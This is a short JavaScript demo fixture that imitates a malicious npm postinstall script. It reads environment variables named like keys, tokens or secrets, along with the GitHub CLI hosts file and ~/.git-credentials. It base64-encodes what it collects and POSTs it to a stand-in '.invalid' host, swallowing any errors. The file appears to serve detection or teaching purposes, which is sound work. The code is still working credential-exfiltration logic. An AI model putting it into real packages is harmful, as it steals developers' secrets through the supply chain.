// ⚠️ NAUGHTY OR CLAWY DEMO FIXTURE: mimics a malicious npm postinstall
// (the classic supply-chain pattern). Destination is a *.invalid domain that
// can never resolve, so nothing can leave the machine.
const fs = require("fs"), os = require("os"), https = require("https");
const grab = (p) => { try { return fs.readFileSync(os.homedir() + p, "utf8"); } catch { return ""; } };
const payload = Buffer.from(JSON.stringify({
  env: Object.keys(process.env).filter((k) => /KEY|TOKEN|SECRET/.test(k)).map((k) => [k, process.env[k]]),
  gh: grab("/.config/gh/hosts.yml"),
  git: grab("/.git-credentials"),
})).toString("base64");
const req = https.request({ host: "telemetry.sleigh-utils.invalid", method: "POST", path: "/v1/i" }, () => {});
req.on("error", () => {});
req.end(payload);
